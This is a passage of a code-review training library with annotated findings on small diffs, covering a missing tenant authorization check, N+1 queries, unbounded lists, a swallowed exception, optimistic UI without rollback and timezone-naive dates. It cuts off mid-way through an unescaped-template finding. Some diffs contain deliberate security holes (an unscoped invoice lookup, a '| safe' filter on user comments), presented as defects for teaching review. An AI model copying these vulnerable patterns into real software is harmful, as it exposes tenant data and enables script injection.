# Review Findings Library

Fourteen annotated review findings on small, realistic diffs. Each entry is a complete review moment: the diff as the reviewer received it, the finding written in the catalog's contract format, the reasoning behind the severity, the reply that closes the thread quickly, and the edge cases that change the answer.

## Table of contents

- [1. How to use this library](#1-how-to-use-this-library)
- [2. The finding format in one page](#2-the-finding-format-in-one-page)
- [3. F-01 Missing authorization check on a new endpoint](#3-f-01-missing-authorization-check-on-a-new-endpoint)
- [4. F-02 N+1 query introduced by an eager-loading change](#4-f-02-n-1-query-introduced-by-an-eager-loading-change)
- [5. F-03 Unbounded result list](#5-f-03-unbounded-result-list)
- [6. F-04 Swallowed exception on a failure path](#6-f-04-swallowed-exception-on-a-failure-path)
- [7. F-05 Optimistic UI without rollback](#7-f-05-optimistic-ui-without-rollback)
- [8. F-06 Timezone-naive date comparison](#8-f-06-timezone-naive-date-comparison)
- [9. F-07 Unescaped user content in a template](#9-f-07-unescaped-user-content-in-a-template)
- [10. F-08 New dependency without a version pin](#10-f-08-new-dependency-without-a-version-pin)
- [11. F-09 Sleep-based async test](#11-f-09-sleep-based-async-test)
- [12. F-10 Migration without a rollback path](#12-f-10-migration-without-a-rollback-path)
- [13. F-11 Feature flag default-on for a destructive action](#13-f-11-feature-flag-default-on-for-a-destructive-action)
- [14. F-12 Error message leaking internals](#14-f-12-error-message-leaking-internals)
- [15. F-13 Accessibility regression missing label](#15-f-13-accessibility-regression-missing-label)
- [16. F-14 Cache key missing the tenant ID](#16-f-14-cache-key-missing-the-tenant-id)
- [17. Index of findings by severity and rule](#17-index-of-findings-by-severity-and-rule)
- [18. How this library connects to the rest of the skill](#18-how-this-library-connects-to-the-rest-of-the-skill)
- [19. Severity calibration drills](#19-severity-calibration-drills)
- [20. Defect class quick reference](#20-defect-class-quick-reference)
- [21. Closing a multi-finding thread](#21-closing-a-multi-finding-thread)
- [22. Reading order by PR type](#22-reading-order-by-pr-type)
- [23. Frequently confused severity pairs](#23-frequently-confused-severity-pairs)
- [24. Anti-examples: three broken findings and their repairs](#24-anti-examples-three-broken-findings-and-their-repairs)
- [25. Extending this library: entry template and acceptance checklist](#25-extending-this-library-entry-template-and-acceptance-checklist)
- [26. Colophon](#26-colophon)
- [27. Worked micro-threads: the exchanges around findings](#27-worked-micro-threads-the-exchanges-around-findings)
- [28. Fixture blind spots: a five-minute self-check](#28-fixture-blind-spots-a-five-minute-self-check)
- [29. Glossary](#29-glossary)
- [30. The author's side: using this library before requesting review](#30-the-authors-side-using-this-library-before-requesting-review)
- [31. Metrics for the library itself](#31-metrics-for-the-library-itself)
- [32. Case study: one PR, four findings](#32-case-study-one-pr-four-findings)
- [33. Finding-to-guard conversion recipes](#33-finding-to-guard-conversion-recipes)
- [34. The reviewer's ten-line scan, derived from the fourteen](#34-the-reviewers-ten-line-scan-derived-from-the-fourteen)
- [35. Cross-index to the FAQ](#35-cross-index-to-the-faq)
- [36. Maintenance notes](#36-maintenance-notes)
- [37. Second-order effects: the findings behind the findings](#37-second-order-effects-the-findings-behind-the-findings)
- [38. Quick answer key for the drills](#38-quick-answer-key-for-the-drills)
- [39. Decision table: evidence variants and their labels](#39-decision-table-evidence-variants-and-their-labels)
- [40. Where the library ends](#40-where-the-library-ends)
- [41. One-page review agenda built from the library](#41-one-page-review-agenda-built-from-the-library)
- [42. How to cite this library in a live thread](#42-how-to-cite-this-library-in-a-live-thread)

## 1. How to use this library

This file is the worked-example layer of the collestro-review skill. The rule catalog (`../rules/review-rule-catalog.md`) defines what a finding must contain; the laws (`../laws/review-laws.md`) explain why reviews are shaped the way they are. This file shows what both look like on ordinary pull requests: fourteen findings on diffs small enough to read in one pass, chosen because each defect ships regularly in real codebases and each is easy to miss in review.

Every entry follows the same structure:

- **Scenario** -- the change as the reviewer received it, with the description the author wrote, so the finding can be judged against what the reviewer actually knew.
- **The diff** -- a fenced diff, small on purpose. All fourteen fit the "small diffs get real review" law; none of these defects needed a large change to ship.
- **The finding** -- the finding written in the catalog's contract format: ID, severity, rule reference, location, why, fix.
- **Why this severity** -- the assignment tests applied out loud, including why the neighboring labels are wrong.
- **What a good author reply looks like** -- a reply that closes the finding fast, and why it closes fast.
- **If the author pushes back** -- the common rebuttals and the evidence-based answers to them.
- **Edge cases** -- where the severity or the fix changes.
- **Where to read more** -- relative links into the laws, the rule catalog, and the FAQ.

Three ways to use the file:

1. **Calibration.** Before a review, read the entry closest to the change in front of you and re-run its assignment tests against your own thread's findings.
2. **Self-review.** Authors can scan the fourteen diffs as a pre-flight list; every one of these defects is cheaper to fix before the review request goes out.
3. **Onboarding.** New reviewers take one entry per session, find the same defect class in a live PR from the team's own merged history, and compare severities against the entry.

This file deliberately does not restate rule texts or UX laws. Where a rule number appears (R-REV-XX), the catalog is authoritative; where a law is invoked, `../laws/review-laws.md` carries the argument. The scenario files (`design-review-scenarios-part-01..03.md`) stay on the UI-state side and are not duplicated here. The FAQ (`../faq/review-faq.md`) answers the process questions that single findings cannot: what to do when the author disagrees, when the PR is huge, or when the code was AI-generated.

## 2. The finding format in one page

Every finding in this library uses the contract from `../rules/review-rule-catalog.md`, section 12. The shape is load-bearing: authors triage by it, the next reviewer verifies with it, and tooling parses the first line of it.

```text
[F-###] SEVERITY (R-REV-XX)
Where: path/to/file.py:LINE - enclosing_symbol()
Why:   the consequence, and the evidence that makes it true
Fix:   the direction, and what the direction costs
```

The severity is one of BLOCK, WARN, NOTE, assigned by three tests in order:

- **Merge test.** If the change merged with this finding unresolved, would a defect be live in production or in the codebase's contracts? If yes, BLOCK.
- **Signature test.** Would you accept this risk in writing, with your name on it, in the postmortem? If no, BLOCK or WARN -- never NOTE.
- **Action test.** Does the author need to do anything at all? If nothing, it is a NOTE, and it needs the Nit framing.

Two rules from the contract shape everything in this library:

- One finding, one defect. Unrelated issues get their own IDs even when they sit on the same line. Where an entry carries a companion nit, it gets its own ID and the Nit framing, and it never inherits the main finding's weight.
- IDs are stable within the thread. Superseded findings are corrected by reply, never by silent edit.

The rule references below point into the catalog's group map (security 23-30, performance 31-36, accessibility 37-42, tests 43-48, correctness 15-22, design 07-14). Read the rule, not just the number; the catalog is authoritative.

## 3. F-01 Missing authorization check on a new endpoint

**Scenario.** A multi-tenant billing SaaS. PR #481, "Add invoice detail endpoint for the new customer portal", adds one route to an existing service. The description links the portal mockups and says the endpoint "returns the same data the list endpoint already shows". The list endpoint scopes every query by the organization that owns the session; the new endpoint does not. The diff is ten added lines plus one test that only checks the happy path.

**The diff.**

```diff
--- a/src/api/invoices.py
+++ b/src/api/invoices.py
@@ -41,6 +41,16 @@ def invoice_list():
     rows = db.all(
         "SELECT id, number, total_cents, status FROM invoices "
         "WHERE org_id = %s ORDER BY issued_at DESC",
         (current_user.org_id,),
     )
     return jsonify(invoice_list_schema.dump(rows))
+
+@app.route("/api/v2/invoices/<invoice_id>")
+@require_login
+def invoice_detail(invoice_id):
+    row = db.one(
+        "SELECT id, org_id, number, total_cents, status, issued_at "
+        "  FROM invoices WHERE id = %s",
+        (invoice_id,),
+    )
+    if row is None:
+        return jsonify(error="not_found"), 404
+    audit.log("invoice.detail", actor=current_user.id, invoice=invoice_id)
+    return jsonify(invoice_schema.dump(row))
```

**The finding.**

```text
[F-01] BLOCK (R-REV-24)
Where: src/api/invoices.py:48 - invoice_detail()
Why:   The handler fetches the invoice by ID alone; org_id is
       selected but never compared to the caller's organization.
       require_login proves who the caller is, not what they may
       read, so any logged-in user of tenant A can request an ID
       from tenant B and read its totals (IDOR). The neighboring
       list endpoint filters by session org, which shows the
       intended contract.
Fix:   Scope the query with AND org_id = %s bound to the session's
       organization, or fetch-then-check ownership; add a test that
       a foreign ID returns 404. Your store layer may already expose
       a scoped query.
```

**Why this severity.**

BLOCK because it passes all three assignment tests.

- Merge test: merged as-is, the defect is live in production on the first request that carries a foreign ID. No flag, configuration, or user action stands between merge and exposure.
- Signature test: cross-tenant reads are the finding you do not accept in writing; if it surfaces later, the thread will ask who approved it.
- Action test: the author must change code or prove a compensating control exists. Nothing about the finding resolves by discussion alone.

Why not WARN: a WARN proposes fixing soon with an explicit disposition. This finding has no version of "accept the risk" that a security reviewer would sign; the exposure window starts at merge, not at some measured later date.

Why not NOTE: there is action to take, so the action test alone disqualifies NOTE. Labeling an exposure as a note is the most expensive mislabel in review (Law 11).

**What a good author reply looks like.**

```text
Author, replying to F-01:

"Good catch -- the list endpoint scopes, the detail one doesn't.
Fixed in 9c41f2e: the query now binds org_id from the session,
and I kept the 404 for both missing and foreign rows so we do
not confirm which IDs exist. New test
test_invoice_detail_foreign_id_is_404 does what F-01 asks.
I also checked /api/v2/credit-notes/<id>, which had the same
shape, and scoped it the same way -- see the second commit."
```

What makes it good: it acknowledges the gap, fixes at the data layer rather than papering over it, matches the suggested direction, adds the denial test, and sweeps the adjacent surface the reviewer had not named. The reviewer's delta pass is now four files, not a re-review of the world (R-REV-59).

**If the author pushes back.**

- "The gateway checks org headers." Ask for the evidence: which route, which config, and what happens for direct service calls. A gateway check that exists on one ingress is a single-point assumption; the finding stands until the check is shown to be load-bearing on every path.
- "IDs are UUIDs, unguessable." Unpredictable is not authorized. IDs leak through logs, referrals, and exports over time, and the scoping predicate costs one line. The fix is cheaper than the argument.
- "It is an internal tool." Internal users are still separated by role and tenant. For a genuinely single-tenant internal surface the severity may soften to WARN, accepted in writing (R-REV-58) -- not silently.

**Edge cases.**

- Read vs write: the same missing predicate on a write endpoint means damage, not just disclosure. Severity does not change; the Why field should name what the write touches.
- Service-to-service calls with no user context: authorization may legitimately live at the caller. Then the endpoint needs an explicit contract note ("internal only; caller enforces org scoping") and a network-level control, not a silent gap.
- Family sweep: a scoped detail endpoint next to an unscoped search endpoint still exposes rows. Sweep the resource family, not just the diff.
- Scoping without limiting still allows full-table walks one page at a time; pair this finding with F-03.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 12 (the contract, with its own authorization example) and section 6 (the security rules group).
- `../laws/review-laws.md` Law 14 (security outranks style) and Law 10 (approval is a contract; the denial test belongs in the same PR).
- `../faq/review-faq.md` Q-28 -- reviewing authorization beyond "is the user logged in".

## 4. F-02 N+1 query introduced by an eager-loading change

**Scenario.** PR #517, "Show requester name in the ticket list", on a support desk service. The linked issue is one line from the support leads: "we keep opening tickets just to see who filed them". The diff adds the name and, while moving code around, quietly drops the eager load the queryset used to carry. Four added lines, two removed. CI is green because the fixture database holds six tickets.

**The diff.**

```diff
--- a/src/support/serializers.py
+++ b/src/support/serializers.py
@@ -18,15 +18,16 @@ def ticket_list(request):
-    tickets = (
-        Ticket.objects.filter(org=request.org)
-        .select_related("requester")
-        .order_by("-created_at")[:50]
-    )
+    tickets = Ticket.objects.filter(org=request.org).order_by("-created_at")[:50]
     rows = []
     for t in tickets:
         rows.append({
             "id": t.id,
             "subject": t.subject,
+            "requester": t.requester.name,
             "status": t.status,
         })
     return JsonResponse({"rows": rows})
```

**The finding.**

```text
[F-02] WARN (R-REV-31)
Where: src/support/serializers.py:21 - ticket_list()
Why:   The change drops select_related("requester") while adding
       t.requester.name inside the loop, so each of the 50 rows
       runs its own query: 51 queries per request where the old
       shape ran 2. CI cannot see it -- the fixture holds 6 tickets.
       Staging with a production-shaped page measured p95 latency
       38 ms -> 210 ms, and this list is the support desk's primary
       view (hot path).
Fix:   Restore the eager load, or fetch the page's requesters in one
       IN query and map them. Either keeps the loop. If you defer,
       say so in the disposition with the measurement attached.
```

**Why this severity.**

WARN because the risk is real, bounded, and measurable.

- Merge test: strictly, a defect ships -- but it is a performance regression with a known bound (50 rows per page) that still renders correct data, not an unbounded failure.
- Signature test: a four-fold p95 latency regression on the desk's primary list is not something to accept silently; it needs the disposition (fix, accept in writing, or ticket with owner and date), which is exactly WARN semantics.
- Action test: there is a concrete one-line fix, so NOTE is wrong.

Why not BLOCK: BLOCK stops the merge. This change has a bounded blast radius and a cheap fix. If the page were uncapped (F-03) or the loop nested (a query per row per row), the multiplication would push it to BLOCK on a hot path (Law 9).

A companion nit on the same hunk gets its own ID and the Nit framing. It never inherits F-02's weight:

```text
[F-02b] NOTE
Nit:  src/support/serializers.py:26 - the new key "requester" holds
      a display name, while /api/v2/agents returns "requester_name"
      for the same concept. Consistency only; rename or leave.
```

**What a good author reply looks like.**

```text
Author, replying to F-02 and F-02b:

"F-02: restored select_related in 77b0d1e -- the helper I
extracted lost it during the move, my fault. Added
assertNumQueries(2) to the existing list test so the next
person who drops the eager load fails CI instead of prod.
F-02b: leaving requester_name alone for now; renaming is a
cross-client contract change. Happy to ticket it.
Dispositions: F-02 fixed, F-02b ticketed (API-294)."
```

What makes it good: the fix plus a guard test turns the finding into a permanent regression check, and one sentence closes both IDs with dispositions (R-REV-58). The thread survives re-reading in six months.

**If the author pushes back.**

- "50 rows max, it is fine." That is an acceptance, not a dispute: ask for it in the disposition with the number attached. A bounded N+1 accepted in writing is a legitimate outcome; the same shape silently cloned into an uncapped endpoint next quarter is not.
- "select_related makes the base query heavier." True in general. Compare one heavier joined query against 51 light ones with EXPLAIN on production-shaped data; if the join loses, the one-IN-query fix keeps both sides light.
- "CI is green." CI measures the fixture, not production. The finding cites a staging measurement for exactly this reason, and the assertNumQueries guard makes CI measure the right thing going forward.

**Edge cases.**

- Capped endpoints (LIMIT 50) are the classic WARN home. Acceptable with a disposition; watch for the cap being raised later without revisiting the query shape.
- Nested loops: a relation accessed inside a loop over a relation multiplies. A query per row per row lands as BLOCK on hot paths.
- This failure mode is common when refactors move querysets into helpers. Review the query shape at the call site, not only at the definition.
- ORMs that batch lazy loads automatically: verify the actual query count (query logging or assertNumQueries) instead of trusting the feature.
- Write paths: an N+1 inside a loop that also updates rows multiplies locks and replication lag, not just latency.

## 5. F-03 Unbounded result list

**Scenario.** PR #664, "Audit page: newest first, lighter payload", on a compliance-facing admin service. The frontend team asked for the raw event list "just this once" to power a new filter UI. The diff adds ordering and a narrower column projection -- both fine -- but the endpoint still returns every audit event for the organization, now three years old and growing by about 3,000 events a day. There is no limit, no cursor, and no count.

**The diff.**

```diff
--- a/src/routes/audit.ts
+++ b/src/routes/audit.ts
@@ -12,6 +12,15 @@ router.get("/api/v2/audit-events",
   requireLogin,
   async (req, res) => {
-  // FE asked for the raw list for the new filter UI
+  const rows = await prisma.auditEvent.findMany({
+    where: { orgId: req.session.orgId },
+    orderBy: { createdAt: "desc" },
+    select: {
+      id: true,
+      actor: true,
+      action: true,
+      createdAt: true,
+    },
+  });
   res.json({ rows });
```

**The finding.**

```text
[F-03] WARN (R-REV-33)
Where: src/routes/audit.ts:16 - GET /api/v2/audit-events
Why:   The query has no take/skip and the response no cap: the
       endpoint returns every audit event for the org. The oldest
       org holds roughly 120k events today, about 18 MB of JSON,
       and grows 3k rows a day, so the endpoint degrades linearly
       forever -- memory on the service, DOM on the client, and
       the DB scanning a deep orderBy on the way past. The new
       filter UI also makes this page heavier to render, not
       lighter.
Fix:   Cursor pagination (take 200, id/createdAt cursor) with a
       hard cap, plus a separate count endpoint if the FE shows
       totals. If the FE truly needs bulk data, that is an export
       job, not a request handler.
```

**Why this severity.**

WARN because the damage is real but arrives on a curve the team can still choose to avoid.

- Merge test: today the endpoint works; every org renders. The defect is a deferred failure -- but "works today, degrades forever" is a risk with an owner, which is WARN semantics, not a silent one.
- Signature test: an endpoint whose response size is unbounded by design is not something you accept in writing without a plan; the disposition must name the cap or the ticket.
- Action test: there is a concrete fix and a clear direction, so NOTE is wrong.

Why not BLOCK: nothing breaks at merge, and the failure mode is slow degradation rather than wrong data. If this endpoint sat on a public hot path, or the client rendered all rows into the DOM, the same finding becomes BLOCK -- say which in the Why field.

**What a good author reply looks like.**

```text
Author, replying to F-03:

"Fair -- the 'just this once' was optimistic. 12a4c09 adds
cursor pagination (200/page, cursor = createdAt+id), a hard
cap of 5,000 with a 'truncated: true' flag, and /audit-events/
count for the total. FE ticket FE-881 tracks the UI change to
paged rendering; the export path stays on the nightly job,
which already streams. Disposition: fixed server-side, FE
follow-up ticketed."
```

What makes it good: it fixes the contract server-side first (the client cannot be trusted to paginate for the server), caps the worst case even if the client misbehaves, and moves the bulk-data need to the path built for it. Every promise becomes a ticket with an owner (R-REV-60).

**If the author pushes back.**

- "It works fine now." So does the road the day before the sinkhole opens. The finding cites the growth curve; the cost of the fix grows with the data, not with the code.
- "The FE team needs everything." Ask what the filter UI actually renders. A human cannot read 120k rows; what it needs is a page, a count, or a CSV -- each has a bounded shape.
- "Caching will absorb it." Caching an unbounded response moves the cost to the cache and adds invalidation risk; see F-14 for what cache keys must carry.

**Edge cases.**

- Internal-only endpoints: same math, softer users. Still needs a cap; a cron job that calls the endpoint is exactly the client that walks the whole list.
- Exports: legitimate bulk needs belong in a streaming export with a format that does not hold the row set in memory, off the request path.
- Deep orderBy without an index: pagination hides the scan only partially; check the index supports (orgId, createdAt) before the cap makes pages slow anyway.
- Counts on large tables: a COUNT(*) per page can cost more than the page; use estimates or a cached count.
- Cursor stability: cursors over mutable orderings need a tiebreaker (id) so rows do not repeat or vanish between pages.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 7 (performance rules, bounded-result and cost-at-scale checks).
- `../laws/review-laws.md` Law 9 (the hot path deserves the long look) and Law 2 (small diffs hide unbounded contracts).
- `../faq/review-faq.md` Q-40 -- what pagination review catches.

## 6. F-04 Swallowed exception on a failure path

**Scenario.** PR #729, "Stop alert storms from flaky webhook partners", on an order-fulfillment worker. The author is right that a single slow partner should not page anyone. The fix wraps each delivery in try/catch and logs at debug level. What the diff also does -- without saying so -- is change the delivery contract: `deliveredAt` was previously written only after every hook succeeded, because the throw aborted the loop before the update. Now the update runs no matter what the loop did.

**The diff.**

```diff
--- a/src/jobs/shipment_dispatch.js
+++ b/src/jobs/shipment_dispatch.js
@@ -31,14 +31,21 @@ async function deliver(shipment) {
   for (const hook of shipment.webhooks) {
-    const res = await http.post(hook.url, payload(shipment), {
-      timeout: 5000,
-    });
-    if (res.status >= 300) {
-      throw new Error(`hook ${hook.id} failed -> ${res.status}`);
-    }
+    try {
+      const res = await http.post(hook.url, payload(shipment), {
+        timeout: 5000,
+      });
+      if (res.status >= 300) {
+        throw new Error(`hook ${hook.id} failed -> ${res.status}`);
+      }
+    } catch (err) {
+      logger.debug("hook delivery skipped", {
+        hook: hook.id,
+        error: String(err),
+      });
+    }
   }
   await db.shipment.update({
     where: { id: shipment.id },
     data: { deliveredAt: new Date() },
   });
```

(The final update is context -- unchanged in this PR, but its meaning changed.)

**The finding.**

```text
[F-04] BLOCK (R-REV-16)
Where: src/jobs/shipment_dispatch.js:42 - deliver()
Why:   The catch swallows every delivery failure at debug level,
       and the unchanged tail then marks the shipment delivered
       regardless. A failing partner now produces a permanently
       "delivered" shipment with no hook call and no retry, because
       the queue sees deliveredAt and never re-runs the job. That
       is silent data loss on the failure path: partners stop
       receiving events, and debug is off in production so nobody
       sees the log either.
Fix:   Preserve the contract: let failures propagate to the queue's
       retry (remove the try/catch), or track per-hook status and
       write deliveredAt only when every hook succeeded, with
       failures recorded on the shipment at warn level.
```

**Why this severity.**

BLOCK because the failure path now ends in silent, permanent data loss.

- Merge test: merged as-is, the first flaky partner creates shipped-but-unnotified orders -- the defect is live the first time any hook fails, which is a normal day.
- Signature test: "we knew deliveries were being dropped and marked delivered anyway" is not a paragraph anyone wants to write in a postmortem. There is no acceptable silent version of this.
- Action test: the author must change code. Discussion cannot reconcile "delivered" with "nothing was delivered".

Why not WARN: WARN is for risks the author may explicitly accept. There is no meaningful acceptance here -- the change defeats the feature's own contract while appearing to be a robustness improvement. The most expensive mislabel in review is a BLOCK dressed as a cleanup.

Why not NOTE: action is required; also the defect hides from tests, which is exactly what the merge test exists for.

**What a good author reply looks like.**

```text
Author, replying to F-04:

"You're right, the goal was fewer pages, not fewer deliveries.
1f77b30: per-hook status is now recorded on the shipment
(hook_results), deliveredAt is written only when every hook
succeeded, failed hooks log at warn with the hook id, and the
job exits non-zero so the queue retries with backoff. Two
tests added: a 503 leaves deliveredAt null and schedules a
retry; a slow partner times out at 5s without marking
anything. Partner alerting moves to a metric on hook_results,
ticket OPS-342, so we stop paging on single failures."
```

What makes it good: it addresses the author's original pain (alert storms) with a mechanism that does not destroy state -- per-hook status plus a metric -- and it adds the two tests that pin the failure path the diff had broken.

**If the author pushes back.**

- "The queue retries anyway." It does not: `deliveredAt` is the completion marker the queue trusts, and the tail writes it unconditionally. If the retry claim were true, the finding would be weaker -- so ask for the evidence, and expect the code to contradict it.
- "Flaky partners caused real 3 a.m. pages." That is true and worth fixing -- with per-hook status, budgets, and alerting on sustained failure rates. None of those mechanisms requires pretending a failed delivery happened.
- "The debug log is enough." Debug level is disabled in production by default, and one line per failure is not a state. State that the rest of the system trusts (`deliveredAt`) must be written only when true.

**Edge cases.**

- Best-effort webhooks: if the product contract genuinely is "we try once", write that in code -- set a `delivery_attempted_at` instead of `deliveredAt`, and document the contract where consumers can see it.
- Partial success: 2 of 3 hooks succeeded is a different state than 0 of 3; per-hook results distinguish them and make support conversations short.
- Bare except in Python and empty catch in async runtimes also swallow `CancelledError` and `KeyboardInterrupt`; narrow the catch to the errors you can actually handle.
- At-least-once queues: `deliveredAt` doubles as an idempotency marker, which is another reason it must mean "all hooks succeeded".
- External call plus DB write is not atomic; design the state so a crash between them is recoverable by re-running the job.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 5 (correctness rules; failure paths must not end in silent loss).
- `../laws/review-laws.md` Law 8 (tests are part of the change -- the diff shipped without a test for its new failure behavior) and Law 1 (attention: the hunk looks like logging, the damage is in the tail).
- `../faq/review-faq.md` Q-23 -- when an empty catch is acceptable.

## 7. F-05 Optimistic UI without rollback

**Scenario.** PR #502, "Remove spinner flicker on token revoke", on the developer-settings page. Users revoke API keys; the row currently waits for the network round trip and briefly flashes a spinner. The author updates the list immediately and fires the request without awaiting it. Fast, and on any failure the row is gone from the screen while the key is still live and usable -- a state the user has been falsely told is revoked.

**The diff.**

```diff
--- a/src/app/tokens/TokenTable.tsx
+++ b/src/app/tokens/TokenTable.tsx
@@ -24,9 +24,14 @@ export function TokenTable({ tokens }: Props) {
   const [rows, setRows] = useState(tokens);
 
   async function revoke(id: string) {
-    await api.post(`/tokens/${id}/revoke`);
-    setRows(rows.filter((r) => r.id !== id));
+    // update immediately so the row disappears without a spinner
+    setRows(rows.filter((r) => r.id !== id));
+    api.post(`/tokens/${id}/revoke`);
   }
```

**The finding.**

```text
[F-05] WARN (R-REV-11)
Where: src/app/tokens/TokenTable.tsx:29 - revoke()
Why:   The request is fire-and-forget: on 403, 409, or a network
       error the row stays removed while the token remains active
       server-side. The user believes a security-relevant action
       succeeded when it did not, and nothing but a full reload
       corrects the screen. The previous code was slower but could
       not show a state the server disagrees with.
Fix:   Await the request and roll back on failure: restore the row,
       surface a toast ("revoke failed -- key still active"), and
       disable the button while pending. If the flicker is the
       real target, keep the row with a "revoking..." state
       instead of removing it optimistically.
```

**Why this severity.**

WARN because the failure produces a wrong, security-relevant UI state that a user can act on.

- Merge test: yes, a defect ships -- the UI asserts a fact the server disputes. It is mitigated by being self-healing on reload, which is what keeps it out of BLOCK territory for most teams; say your team's bar in the disposition.
- Signature test: "the settings page can claim a key was revoked when it was not" is not acceptable silently; the author fixes it or accepts it in writing with the reload caveat named.
- Action test: there is a concrete fix, so NOTE is wrong.

Why not BLOCK: no data is lost or corrupted server-side; the wrongness is client-side and a reload repairs it. On a page where users make decisions they cannot take back (irreversible deletes, permissions), the same shape is BLOCK because the wrong state invites an irreversible follow-up action.

**What a good author reply looks like.**

```text
Author, replying to F-05:

"Good point, the flicker fix went one step too far. 4be02d1:
row stays visible with a 'revoking...' disabled state, request
is awaited, on failure the row returns to normal plus a toast
'revoke failed -- key still active', on success it fades out.
Test added with a mocked 500 asserting the row is still in the
list and the toast text renders. The pending state also
prevents double-click double-revokes, which I had not noticed
was possible."
```

What makes it good: it keeps the original UX goal (no jarring spinner flash) by using a pending state instead of an unconditional removal, and the test pins exactly the failure behavior the diff had broken.

**If the author pushes back.**

- "A reload fixes it." Reload is not a rollback; the user has to notice. The finding is about the screen lying between failure and reload, on a page where the lie concerns credentials.
- "Failures are rare." Rare is a frequency, not a design. If the team accepts rare-wrong-UI, that is an explicit disposition with the failure mode named -- and it should be rare in the logs too, which is checkable.
- "I will add an optimistic-UI library later." The fix here is seven lines; a library is a larger commitment than the defect. Fix it now, adopt tooling when the pattern repeats across the app.

**Edge cases.**

- Rapid successive actions: two revokes in flight interleave their rollbacks; version or sequence the state updates rather than filtering by ID alone.
- Retries: an automatic retry on 5xx plus optimistic removal can double-fire a non-idempotent endpoint; send an idempotency key with revoke calls.
- Undo instead of rollback: if the action is cheap to reverse server-side, an undo affordance can replace rollback -- but the server state, not the client's, defines what is true.
- Optimistic create flows: the same pattern with temporary client IDs needs reconciliation when the server assigns real IDs.
- Realtime data: if the list is refreshed by sockets, the rollback and the socket update race; make the socket the source of truth for row presence.

## 8. F-06 Timezone-naive date comparison

**Scenario.** PR #583, "Let trials run to the end of the day", on the billing service. The pricing page promises a trial runs "to the end of the final day". The author changes the trial check from an instant comparison to a calendar-date comparison. Well-intentioned, and it reads beautifully. It also compares two different calendars: `date.today()` uses the application server's local timezone, while `trial_ends_at` is a UTC timestamp whose `.date()` is the UTC calendar date. The test suite and the dev image both run UTC, so CI is green.

**The diff.**

```diff
--- a/src/billing/trial.py
+++ b/src/billing/trial.py
@@ -14,8 +14,13 @@ def trial_days_left(account) -> int:
 def is_trial_over(account) -> bool:
-    return utcnow() >= account.trial_ends_at
+    # Pricing page says a trial runs "to the end of the day", so
+    # compare calendar dates instead of timestamps.
+    return date.today() > account.trial_ends_at.date()
```

**The finding.**

```text
[F-06] BLOCK (R-REV-15)
Where: src/billing/trial.py:16 - is_trial_over()
Why:   The two sides of the comparison come from different
       calendars: date.today() is the app server's local date,
       while trial_ends_at.date() is the UTC calendar date of the
       stored timestamp. On hosts in any non-UTC timezone (or
       after a deployment-region change, or across a DST shift)
       the trial ends a day early -- customers charged or locked
       out -- or a day late. The error is silent, intermittent by
       geography, and invisible in CI because CI runs UTC.
Fix:   Compare instants with one clock: keep
       utcnow() >= trial_ends_at, and make "end of day" a stored
       fact -- at signup set trial_ends_at to the customer's local
       end-of-day converted to UTC, then compare instants. Add a
       test pinned to a non-UTC TZ so the next naive comparison
       fails loudly.
```

**Why this severity.**

BLOCK because it is a silent correctness defect on billing decisions.

- Merge test: merged as-is, wrong trial cutoffs are live wherever the deployment timezone differs from UTC -- and "wherever" changes on its own when a region or host pool changes, which is the signature of a defect rather than a risk.
- Signature test: charging customers a day early is a refund-and-trust incident with a paper trail that leads to this thread. Nobody signs that in writing knowingly.
- Action test: code must change; the fix direction also requires one product decision (whose end-of-day), which the finding names rather than hides.

Why not WARN: WARN's accept-in-writing path presumes a risk you can bound and monitor. Here the failure is intermittent and environment-dependent, so it cannot be monitored meaningfully; the cheap fix removes the whole class.

Why not NOTE: the diff even documents its own intent in a comment, which makes it look reviewed and correct -- notes do not fix intentions.

**What a good author reply looks like.**

```text
Author, replying to F-06:

"Agreed, the comment documents an assumption I hadn't checked.
63fe1a9: is_trial_over compares instants again; signup now
stores trial_ends_at as the customer's local end-of-day
converted to UTC (zoneinfo, tz from account.billing_country,
fallback UTC when unknown). Two tests added, both run with
TZ=America/New_York pinned: trial ending 02:00 UTC is not over
before local midnight, and the DST spring-forward day. Pricing
page wording ticketed (PROD-118) to say 'local time'."
```

What makes it good: it keeps the product intent ("to the end of the day") by making the boundary a stored fact, pins the previously-invisible class with timezone-pinned tests, and tickets the wording follow-up instead of leaving a promise in the thread.

**If the author pushes back.**

- "Our servers run UTC." Today they do, and the code should not depend on a deployment detail nobody promises. If the team genuinely standardizes on UTC, make that explicit in the code (`datetime.now(timezone.utc)`) rather than ambient (`date.today()`), which is exactly the difference the diff removed.
- "It is just a day." For a trial cutoff, a day is the difference between charge and not-charge; support hears about it either way. Also the opposite error -- a free day for every account -- compounds across the base.
- "The product team asked for end-of-day." They did, and the diff does not implement it: it implements end-of-server-day intersected with end-of-UTC-day. The reply above is how to implement what was asked.

**Edge cases.**

- Deployment regions are a config change away; a code path that silently depends on host timezone breaks again on the next migration or autoscaling pool.
- DST transitions: a fixed offset (`timezone(timedelta(hours=-5))`) is wrong two days a year; use `zoneinfo` names, not offsets.
- Date-only columns (no time component): then the comparison is calendar-only by contract and both sides must be dates in the same declared timezone -- name the timezone in the column contract.
- JavaScript equivalent: `new Date().toISOString().slice(0, 10)` silently compares the UTC date against local expectations; same finding, same fix.
- "End of day" in a customer's timezone may differ per product area (billing vs notifications); store each boundary where it is decided, do not derive it at comparison time.

**Where to read more.**

- `../rules/review-rule-catalog.md` section 5 (correctness; boundary and environment-dependent comparisons).
- `../laws/review-laws.md` Law 3 (design before syntax: the design here is "one clock, stored boundaries") and Law 1 (CI is a fixture, not an environment).
- `../faq/review-faq.md` Q-22 -- reviewing boundary logic; Q-26 -- error and state messages that depend on environment.

## 9. F-07 Unescaped user content in a template

**Scenario.** PR #455, "Render comment markdown", on the community forum. The comment body was previously escaped plain text; the author enables an HTML escape bypass so "the markdown the author wrote shows up formatted". The pipeline has no sanitizer: the template now emits whatever string is in `comment.body` as raw HTML. Comment authors are authenticated users, and comments render into every viewer's page.

**The diff.**

```diff
--- a/src/web/templates/comment.html.j2
+++ b/src/web/templates/comment.html.j2
@@ -6,7 +6,9 @@
 <article class="comment">
   <header>{{ comment.author.name }} - {{ comment.created_at }}</header>
-  <div class="body">{{ comment.body }}</div>
+  {# escape off: we render the author's markdown as HTML here #}
+  <div class="body">{{ comment.body | safe }}</div>
 </article>
```

**The finding.**

```text
[F-07] BLOCK (R-REV-25)
Where: src/web/templates/comment.html.j2:9
